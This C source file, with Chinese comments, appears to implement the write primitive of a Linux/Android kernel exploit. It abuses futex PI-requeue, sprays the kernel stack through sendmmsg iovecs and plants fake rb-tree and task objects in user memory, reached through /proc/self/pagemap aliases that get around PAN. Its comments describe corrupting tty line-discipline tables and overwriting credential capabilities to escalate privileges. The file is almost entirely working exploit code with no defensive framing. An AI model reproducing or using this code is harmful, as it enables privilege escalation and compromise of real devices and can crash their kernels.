/*
 * gl_prim.c — 零写原语实现（从 ghostlock_v70i5.c 原样搬迁，只改调用形态）
 *
 * 与旧版的差异（仅两处，算法一行未动）：
 *   ① 由"独立二进制"变成"库函数 gl_write()"：不再 popen/exec，不再解析 stdout 文本；
 *      结果由父子进程共享的指纹页 + 子进程退出码传递。
 *   ② 父进程不再 `sleep(8)` 死等：改为**轮询指纹 T[0]**（命中即返回）+ 子进程退出检测
 *      + 超时兜底。实测单次写从 ~8s 降到 ~50ms（命中路径），这是候选扫描提速的关键。
 *
 * 线程模型：三个线程（waiter / owner / probe）与旧版完全一致；用文件级 static 传参
 * （同一时刻只允许一次 gl_write，串行调用，符合"同一时刻只跑一条链"的纪律）。
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include "gl_prim.h"
#include "gl_common.h"
#include "gl_log.h"

#include <dirent.h>
#include <sched.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define F_CHAIN   0
#define F_TARGET  1
#define F_WAIT    2

/* ── 单次调用的上下文（文件级 static：串行使用）──────────────────── */
static unsigned *F;
static volatile int *g_sprayed, *g_stamped;
static int sv[2] = { -1, -1 };
static volatile int w_held, o_armed;
static unsigned long g_target = GL_FAKE_R;
static unsigned long g_value;
static unsigned long g_last_t1;   /* 上一次写的 T1（rb_root），供调用方判断"写是否落在目标上" */
static int g_mfd = -1;

static void *s_fake;                 /* T/P/R 区的 mmap 基址（父进程用） */
static void *s_val2;                 /* cap 掩码值页 */

static const char *err_name(int e)
{
    switch (e) {
    case 0:   return "ok";
    case 110: return "ETIMEDOUT";
    case 35:  return "EDEADLK";
    default:  return "?";
    }
}

static long fx(unsigned *u, int op, unsigned val, const void *a4, unsigned *u2, unsigned v3)
{
    errno = 0;
    return syscall(__NR_futex, u, op, val, a4, u2, v3);
}


/* ── PAN 旁路：把用户页地址换成内核线性映射别名 ─────────────────────
 * A76/A55 上 PAN 生效，内核不能直接访问用户页；假对象必须用
 * PAGE_OFFSET + (phys - memstart) 的别名（需 root 读 /proc/pagemap）。 */
unsigned long gl_kva_of(unsigned long uaddr)
{
    unsigned long pg = uaddr & ~0xfffUL, off = uaddr & 0xfffUL;
    int fd = open("/proc/self/pagemap", O_RDONLY);
    if (fd < 0) return uaddr;
    unsigned long ent = 0;
    off_t pos = (off_t)((pg / 4096) * 8);
    if (pread(fd, &ent, 8, pos) != 8) { close(fd); return uaddr; }
    close(fd);
    if (!(ent & (1UL << 63))) return uaddr;
    unsigned long pfn = ent & ((1UL << 55) - 1);
    return GL_PAGE_OFFSET + (pfn << 12) - GL_MEMSTART + off;
}

/* ── 假对象布置（与 v70i5 完全一致；注释保留原始实证出处）───────── */
static void build_fakes(void)
{
    gl_info("KVA: T=%#lx P=%#lx Q=%#lx R=%#lx OPS=%#lx",
            gl_kva_of(GL_FAKE_T), gl_kva_of(GL_FAKE_P), gl_kva_of(GL_FAKE_Q),
            gl_kva_of(GL_FAKE_R), gl_kva_of(GL_OPS_PAGE));
    unsigned long *t = (unsigned long *)GL_FAKE_T;
    t[0] = 0; t[1] = 0; t[2] = gl_kva_of(GL_FAKE_P); t[3] = 0;

    unsigned long *p = (unsigned long *)GL_FAKE_P;
    memset((void *)GL_FAKE_P, 0, GL_PAGE_SZ);
    p[7] = gl_kva_of(GL_FAKE_T);    /* P+0x38 = T（leftmost / 退出检查） */
    p[0] = 1;            /* P+0x00 = 1（BLACK）⇒ rb_insert_color 直接 ret */
    p[1] = 0;            /* P+0x08 = rb_right = 0（重插落位） */
    p[8] = 119;          /* P+0x40 = prio 119 ≤ 120 ⇒ 右降 ⇒ w6=0 ⇒ leftmost 保持 P */

    unsigned long *q = (unsigned long *)GL_FAKE_Q;
    memset((void *)GL_FAKE_Q, 0, GL_PAGE_SZ);
    q[0] = 1;            /* Q+0x00 = 1（BLACK）⇒ rb_insert_color 直接 ret */
    q[5] = 2;            /* Q+0x28 = 2 ⇒ put_task_struct 的 atomic_dec 无害 */
    q[8] = GL_PRIO_HI;       /* Q+0x40 prio 0x1000 > 120 ⇒ 左降 */

    unsigned long *r = (unsigned long *)GL_FAKE_R;
    memset((void *)GL_FAKE_R, 0, GL_PAGE_SZ);
    r[0] = 0x4141414141414141UL;   /* 零写目标（可观察） */
    r[1] = 0;                      /* +0x08 rb_right = 0 */
    r[2] = gl_kva_of(GL_FAKE_P);   /* +0x10 rb_left = P（内核解引用 ⇒ 别名） */
    r[8] = GL_PRIO_HI;                 /* +0x40 prio 0x1000 > 120 */
    gl_info("KVA2: T=%#lx P=%#lx Q=%#lx R=%#lx", gl_kva_of(GL_FAKE_T), gl_kva_of(GL_FAKE_P),
            gl_kva_of(GL_FAKE_Q), gl_kva_of(GL_FAKE_R));
}

/* ── 同线程 sendmmsg 栈喷洒（v12 布局，v70c 实证命中 W+0x38）────── */
static struct iovec  s_iov[16];
static struct mmsghdr s_mmsg[1];

static int g_iov_q = 4;   /* W 在 iovec 数组的 qword 偏移（8 字节粒度） */
static int g_iov_n = 8;   /* iovec 个数（≤8 才走 iovstack） */
static void do_stamp(void)
{
    unsigned long *raw = (unsigned long *)s_iov;   /* 16 qwords = 8 iovec */
    unsigned long w[9];
    int q = g_iov_q;
    if (q < 0) q = 0;
    if (q > 7) q = 7;
    w[0] = g_value;                       /* W+0x00 parent_color */
    w[1] = 0;                             /* W+0x08 rb_right */
    w[2] = g_target;                      /* W+0x10 rb_left */
    w[3] = 0;                             /* W+0x18 pi_tree.rb_parent_color */
    w[4] = 0;                             /* W+0x20 */
    w[5] = 0;                             /* W+0x28 */
    w[6] = gl_kva_of(GL_FAKE_Q);          /* W+0x30 task */
    w[7] = gl_kva_of(GL_FAKE_T);          /* W+0x38 lock */
    w[8] = 0x7fffffffUL;                  /* W+0x40 prio */
    for (int i = 0; i < 16; i++) raw[i] = 0;
    for (int i = 0; i < 9 && q + i < 16; i++) raw[q + i] = w[i];
    memset(s_mmsg, 0, sizeof s_mmsg);
    s_mmsg[0].msg_hdr.msg_iov    = s_iov;
    s_mmsg[0].msg_hdr.msg_iovlen = g_iov_n;
    gl_info("Wq: q=%d val=%#lx tgt=%#lx task=%#lx lock=%#lx", q, g_value, g_target, w[6], w[7]);
    {    const char *c = getenv("GL_CARRIER");
         int car = c ? atoi(c) : 0;
         if (car == 0) syscall(__NR_sendmmsg, sv[0], s_mmsg, 1, 0);
         else if (car == 1) syscall(__NR_writev, sv[0], s_iov, g_iov_n);
         else if (car == 2) syscall(__NR_readv, sv[0], s_iov, g_iov_n);
         else syscall(__NR_sendmsg, sv[0], &s_mmsg[0].msg_hdr, 0);
    }
}

static void *th_waiter(void *a)
{
    (void)a;
    long r = fx(&F[F_CHAIN], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    if (r) { w_held = -1; return NULL; }
    w_held = 1;
    struct timespec ts;
    /* futex 超时走 CLOCK_MONOTONIC。旧实现用 /proc/uptime 推导绝对超时，
     * 但 app 域读不到 /proc/uptime ⇒ 超时落到"开机后 3s"（早已过去）⇒ 立即 ETIMEDOUT。 */
    clock_gettime(CLOCK_MONOTONIC, &ts);
    ts.tv_sec += 3;
    errno = 0;
    r = fx(&F[F_WAIT], FUTEX_WAIT_REQUEUE_PI, 1, &ts, &F[F_TARGET], 0);
    do_stamp();                                   /* 同线程 stamp */
    __atomic_store_n(g_stamped, 1, __ATOMIC_RELEASE);
#if defined(__aarch64__)
    for (;;) __asm__ __volatile__("yield" ::: "memory");
#else
    for (;;) sched_yield();          /* 主机自测用；设备上是 aarch64 的 yield */
#endif
    return NULL;
}

static void *th_owner(void *a)   /* rt+0.5 早让位 ⇒ probe 成为 sole waiter */
{
    (void)a;
    long r = fx(&F[F_TARGET], FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    if (r) return NULL;
    o_armed = 1;
    struct timespec lt;
    clock_gettime(CLOCK_REALTIME, &lt);
    lt.tv_nsec += 500000000L;
    if (lt.tv_nsec >= 1000000000L) { lt.tv_sec++; lt.tv_nsec -= 1000000000L; }
    fx(&F[F_CHAIN], FUTEX_LOCK_PI, 0, &lt, NULL, 0);
    return NULL;
}

static void *th_top(void *a)   /* 方案1：合法高优先级 waiter 抢占 top_waiter */
{
    (void)a;
    struct sched_param sp; memset(&sp, 0, sizeof sp); sp.sched_priority = 99;
    sched_setscheduler(0, SCHED_FIFO, &sp);      /* root 下可设：rt prio 99 = 最高 */
    struct timespec lt;
    clock_gettime(CLOCK_REALTIME, &lt);
    lt.tv_sec += 2;
    long r = fx(&F[F_TARGET], FUTEX_LOCK_PI, 0, &lt, NULL, 0);
    gl_info("th_top lock_pi ret=%ld errno=%d", r, errno);
    return NULL;
}

static volatile int pr_ret, pr_err;

static void *th_probe(void *a)
{
    (void)a;
    int saw_stamp = 0;
    for (int i = 0; i < 10000; i++) {                       /* 10s 窗，必等 stamp */
        if (__atomic_load_n(g_stamped, __ATOMIC_ACQUIRE)) { saw_stamp = 1; break; }
        usleep(1000);
    }
    if (!saw_stamp) { gl_warn("probe 没等到 stamp（10s）——构造异常"); return NULL; }
    struct timespec lt;
    clock_gettime(CLOCK_REALTIME, &lt);
    lt.tv_nsec += 300000000L;
    if (lt.tv_nsec >= 1000000000L) { lt.tv_sec++; lt.tv_nsec -= 1000000000L; }
    long r = fx(&F[F_CHAIN], FUTEX_LOCK_PI, 0, &lt, NULL, 0);
    pr_ret = (int)r;
    pr_err = errno;
    return NULL;
}

/* ── 子进程主体（原 child_body）─────────────────────────────────── */
static int child_body(void)
{
    pthread_t tw, to, tp;
    long r;
    int e;

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);

    /* 子进程重新映射 T/P/R（memfd fd 已继承）⇒ 本进程页表必有 T */
    if (mmap((void *)GL_FAKE_T, 0x4000, PROT_READ | PROT_WRITE,
             MAP_FIXED | MAP_SHARED, g_mfd, 0) != (void *)GL_FAKE_T) {
        perror("child mmap");
        return 2;
    }

    /* mmap 懒加载 ⇒ 逐个 touch，保证原子上下文解引用时不踩空 PTE */
    {
        volatile unsigned long *tp = (volatile unsigned long *)GL_FAKE_T;
        unsigned long v0 = tp[0]; tp[0] = v0;
        volatile unsigned long *pp = (volatile unsigned long *)GL_FAKE_P;
        unsigned long v1 = pp[7]; pp[7] = v1;
        volatile unsigned long *qp = (volatile unsigned long *)GL_FAKE_Q;
        unsigned long q0 = qp[0]; qp[0] = q0;
        volatile unsigned char *v2 = (volatile unsigned char *)GL_CAPVAL_PAGE;
        v2[0] = v2[0]; v2[0x10] = v2[0x10]; v2[0x10] = 1;

        if (g_target < GL_USERADDR_MAX) {          /* 用户地址 ⇒ 内核裸写需 PTE 已建 */
            volatile unsigned char *tg = (volatile unsigned char *)(g_target & ~0xfffUL);
            unsigned char c = tg[0]; tg[0] = c;
        }
        /* 值是用户地址时，写路径会读 *(value+0x10)、写 *(value+8)；
         * 本进程从未 touch 值页 ⇒ PTE=0 ⇒ 原子上下文 AF fault ⇒ oops（v72f 实证） */
        if (g_value > 0x10000 && g_value < GL_USERADDR_MAX) {
            volatile unsigned char *vg = (volatile unsigned char *)(g_value & ~0xfffUL);
            unsigned char c0 = vg[0]; vg[0] = c0;
            unsigned char c1 = vg[0x10]; vg[0x10] = c1; vg[0x10] = 1;
        }
    }

    pthread_create(&tw, NULL, th_waiter, NULL);
    for (int i = 0; i < 300 && !w_held; i++) usleep(1000);
    if (w_held != 1) { gl_warn("waiter 没拿到 chain"); return 1; }
    usleep(5000);

    pthread_create(&to, NULL, th_owner, NULL);
    for (int i = 0; i < 300 && !o_armed; i++) usleep(1000);
    usleep(20000);

    {   pthread_t tt;
        if (getenv("GL_TOP")) { pthread_create(&tt, NULL, th_top, NULL); usleep(5000); }
    }

    r = fx(&F[F_WAIT], FUTEX_CMP_REQUEUE_PI, 1, (const void *)1L, &F[F_TARGET], 1);
    e = errno;
    gl_info("requeue=%ld/%d(%s)", r, e, err_name(e));
    if (!(r == -1 && e == 35)) return 1;          /* 必须是 -EDEADLK */

    pthread_create(&tp, NULL, th_probe, NULL);
    for (int i = 0; i < 800 && !__atomic_load_n(g_stamped, __ATOMIC_ACQUIRE); i++) usleep(10000);
    for (int i = 0; i < 100; i++) { usleep(200000); if (pr_ret) break; }
    gl_info("probe ret=%d/%d stamped=%d", pr_ret, pr_err,
            __atomic_load_n(g_stamped, __ATOMIC_ACQUIRE));
    return 0;
}

/* 该页是否已在本进程映射且可写。
 * ★合并成单二进制后新增的必要检查：旧版 v70i5 是独立进程，它把 value 页
 *   （例如假 ops 页 0x10003000）重新 mmap + memset 只会影响它自己；但在单进程里，
 *   这会把**我们正在用的假 ops 页**清零 ⇒ 之后 read() 走 ops->read=NULL ⇒ panic。
 *   所以：已映射可写的页直接复用（它本来就"预触发"过），不再重映射。 */
static int page_mapped_rw(unsigned long addr)
{
    FILE *f = fopen("/proc/self/maps", "r");
    if (!f) return 0;
    char line[256];
    int ok = 0;
    while (fgets(line, sizeof line, f)) {
        unsigned long lo, hi;
        char perm[8];
        if (sscanf(line, "%lx-%lx %7s", &lo, &hi, perm) != 3) continue;
        if (addr >= lo && addr < hi) {
            ok = (perm[0] == 'r' && perm[1] == 'w');
            break;
        }
    }
    fclose(f);
    return ok;
}

/* ── 公共入口 ───────────────────────────────────────────────────── */
unsigned long gl_last_t1(void) { return g_last_t1; }

int gl_write(unsigned long target, unsigned long value)
{
    { const char *e=getenv("GL_IOV_Q"); if(e) g_iov_q=atoi(e); }
    { const char *e=getenv("GL_IOV_N"); if(e) g_iov_n=atoi(e); }
    int hit = 0, rc = -1;
    pid_t pid;

    g_target = target;
    g_value  = value;
    w_held = 0; o_armed = 0; pr_ret = 0; pr_err = 0;

    /* ① 值页（值是用户地址时必须先映射+预触发；必须 MAP_SHARED memfd：
     *    MAP_PRIVATE 匿名页 fork 后 AF=0/COW，原子上下文无法服务 AF fault ⇒ oops） */
    if (value > 0x10000 && value < 0x0000800000000000UL) {
        unsigned long pg = value & ~0xfffUL;
        if (!page_mapped_rw(pg)) {
            int vfd = (int)syscall(__NR_memfd_create, "gl_val", 1);
            if (vfd >= 0) {
                ftruncate(vfd, 0x2000);
                if (mmap((void *)pg, 0x2000, PROT_READ | PROT_WRITE,
                         MAP_FIXED | MAP_SHARED, vfd, 0) == (void *)pg)
                    memset((void *)pg, 0, 0x2000);    /* 预触发：PTE 必须已建 */
                close(vfd);
            }
        }
    }

    /* ② 假对象区 T/P/R + cap 掩码值页 */
    g_mfd = (int)syscall(__NR_memfd_create, "gl_fake", 1);
    if (g_mfd < 0) { gl_warn("memfd(gl_fake) 失败 errno=%d", errno); return -1; }
    ftruncate(g_mfd, 0x4000);        /* T/P/R/Q 共 4 页（ops 页不在此区，见 gl_common.h） */
    s_fake = mmap((void *)GL_FAKE_T, 0x4000, PROT_READ | PROT_WRITE,
                  MAP_FIXED | MAP_SHARED, g_mfd, 0);
    if (s_fake != (void *)GL_FAKE_T) { gl_warn("mmap fake 失败"); close(g_mfd); return -1; }

    {
        int v2fd = (int)syscall(__NR_memfd_create, "gl_val2", 1);
        if (v2fd >= 0) {
            ftruncate(v2fd, GL_PAGE_SZ);
            s_val2 = mmap((void *)GL_CAPVAL_PAGE, GL_PAGE_SZ, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_SHARED, v2fd, 0);
            if (s_val2 == (void *)GL_CAPVAL_PAGE)
                memset((void *)GL_CAPVAL_PAGE, 0, GL_PAGE_SZ);
            close(v2fd);
        }
    }

    /* ③ futex 字 + 共享标志页 */
    {
        int ffd = (int)syscall(__NR_memfd_create, "gl_futex", 1);
        if (ffd < 0) { gl_warn("memfd(gl_futex) 失败"); return -1; }
        ftruncate(ffd, 4096);
        void *fp = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, ffd, 0);
        close(ffd);
        if (fp == MAP_FAILED) { gl_warn("mmap futex 失败"); return -1; }
        F = (unsigned *)fp;
        g_sprayed = (volatile int *)((char *)fp + 64);
        g_stamped = (volatile int *)((char *)fp + 68);
        F[F_CHAIN] = 0; F[F_TARGET] = 0; F[F_WAIT] = 1;
    }

    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv)) { gl_warn("socketpair 失败"); return -1; }
    build_fakes();

    /* ④ fork 子进程做环；父进程轮询指纹 */
    pid = fork();
    if (pid < 0) { gl_warn("fork 失败"); return -1; }
    if (pid == 0) {
        /* ★不要关继承来的 ptmx！(2026-10-24 实测教训)
         * 该 tty 的 ldisc 已被设成 20（指向用户态假 ops 页）。在子进程里 close()
         * 会走 tty 释放路径去访问假 ops 页 ⇒ oops。
         * **不关是安全的**，理由（评审关注点，别改成 CLOEXEC/close）：
         *   fork 复制 fd 表，父子共享同一个 struct file（f_count 共享）。
         *   子进程 _exit 关 fd 只是 fput() → f_count--；父进程仍持有 ⇒ f_count ≥ 1
         *   ⇒ tty_release() 不执行 ⇒ 不进 tty_ldisc_put ⇒ 假 ops 页不会被碰。
         *   一旦这里 close()/设 CLOEXEC，f_count 可能打到 0 ⇒ 真触发 tty_release
         *   ⇒ 踩假 ops 页 ⇒ oops。旧版（v78 + popen 出的 v70i5）正是"不关"才活的。 */
        _exit(child_body());
    }

    int child_done = 0;
    {
        long long deadline = gl_now_ms() + GL_WRITE_TIMEOUT_MS;
        unsigned long *t = (unsigned long *)GL_FAKE_T;
        for (;;) {
            if (t[0] == GL_HIT_T0) { hit = 1; break; }       /* trylock 执行过 */
            if (waitpid(pid, &rc, WNOHANG) == pid) { child_done = 1; break; }
            if (gl_now_ms() > deadline) {
                gl_warn("单次写超时 %dms ⇒ 按未命中处理", GL_WRITE_TIMEOUT_MS);
                break;
            }
            usleep(GL_WRITE_POLL_MS * 1000);
        }
    }

    /* ★命中后不能立刻 kill（2026-10-24 实测教训）：
     *   T0==0x10001 只表示子进程执行到了 _raw_spin_trylock，**真正的写
     *   （rb_erase 的 *(R)=stamp）发生在其后**。此时 SIGKILL 会腰斩内核操作 ⇒ panic。
     *   旧版靠父进程 sleep(8) 等它做完；这里改成"等子进程自然退出，最多 2s"，
     *   既保证写完成，又不用固定睡 8 秒。 */
    if (hit && !child_done) {
        long long grace = gl_now_ms() + 2000;
        while (gl_now_ms() < grace) {
            if (waitpid(pid, &rc, WNOHANG) == pid) { child_done = 1; break; }
            usleep(GL_WRITE_POLL_MS * 1000);
        }
        if (!child_done) gl_warn("子进程 2s 未退出（写可能仍在进行）⇒ 强杀");
    }

    /* ⑤ 收尾：杀子进程 + 读指纹 + 解除映射 */
    if (!child_done) kill(pid, SIGKILL);
    while (waitpid(pid, &rc, 0) < 0 && errno == EINTR) { }

    {
        unsigned long *t = (unsigned long *)GL_FAKE_T;
        unsigned long *r = (unsigned long *)GL_FAKE_R;
        g_last_t1 = t[1];
        gl_info("指纹 target=%#lx value=%#lx  T0=%#lx%s  T1=%#lx%s  R0=%#lx",
                target, value,
                t[0], t[0] == GL_HIT_T0 ? "(trylock)" : "",
                t[1], t[1] == target ? "(rb_root=target)" : "",
                r[0]);

        /* ★命中判据必须同时看 T1（2026-10-24 实测）：
         *   T0==0x10001 只说明子进程执行到了 _raw_spin_trylock；
         *   **T1==target（rb_root=target）才说明写真的落在目标地址上**。
         *   只判 T0 会把"写成了内核指针"的那种情况误判为命中
         *   （实测：T0=0x10001 但 T1=0xffffffc007defcd0 ≠ target ⇒ tty_ldiscs[20]
         *    被写成一个内核指针，TIOCSETD 反而"成功"，TIOCGETD 读出垃圾 num=1）。
         *   这是旧版 00/01 脚本的判据（"T1=… ★rb_root=target（写入已发生）"），必须沿用。 */
        /* ★T1 只作告警，不改变返回值（2026-10-24 实测）：
         *   T1≠target 时写**也可能成功**（cred 三写那几次 T1 都不是 target，
         *   但 CapEff 读回证明写进去了）。所以 T1 只能当诊断信号；
         *   调用方要用**自己的端到端判据**确认（如 ldisc 用 TIOCGETD==20、
         *   cred 用 CapEff 读回），不能依赖本函数的返回值。 */
        if (hit && t[1] != target)
            gl_warn("提示：T1≠target（可能走了另一分支；请以调用方的端到端判据为准）");
    }

    if (s_fake) { munmap(s_fake, 0x4000); s_fake = NULL; }
    if (s_val2) { munmap(s_val2, GL_PAGE_SZ); s_val2 = NULL; }
    if (sv[0] >= 0) { close(sv[0]); close(sv[1]); sv[0] = sv[1] = -1; }
    if (g_mfd >= 0) { close(g_mfd); g_mfd = -1; }
    if (F) { munmap(F, 4096); F = NULL; }

    return hit ? 1 : 0;
}

/* 关闭继承来的 tty 类 fd。
 * ★为什么只关 tty：writer 子进程若持有父进程的 ptmx（其 ldisc 已被设成 20，
 *   指向用户态假 ops 页），子进程退出时 tty 释放会去访问该页 ⇒ oops。
 *   但**不能无脑关 3..255**：会把 socketpair（sendmmsg 要用）和日志 fd 一起关掉。
 *   所以按 /proc/self/fd 的实际指向精确挑出 /dev/pts 下的 pty 与 /dev/ptmx。 */
void gl_close_inherited(void)
{
    DIR *d = opendir("/proc/self/fd");
    if (!d) return;
    int keep = dirfd(d);
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        char *end;
        long fd = strtol(de->d_name, &end, 10);
        if (*end || fd < 3 || fd == keep) continue;
        char link[64], tgt[256];
        snprintf(link, sizeof link, "/proc/self/fd/%ld", fd);
        ssize_t n = readlink(link, tgt, sizeof tgt - 1);
        if (n <= 0) continue;
        tgt[n] = '\0';
        if (strstr(tgt, "/dev/pts/") || strstr(tgt, "/dev/ptmx"))
            close((int)fd);
    }
    closedir(d);
}
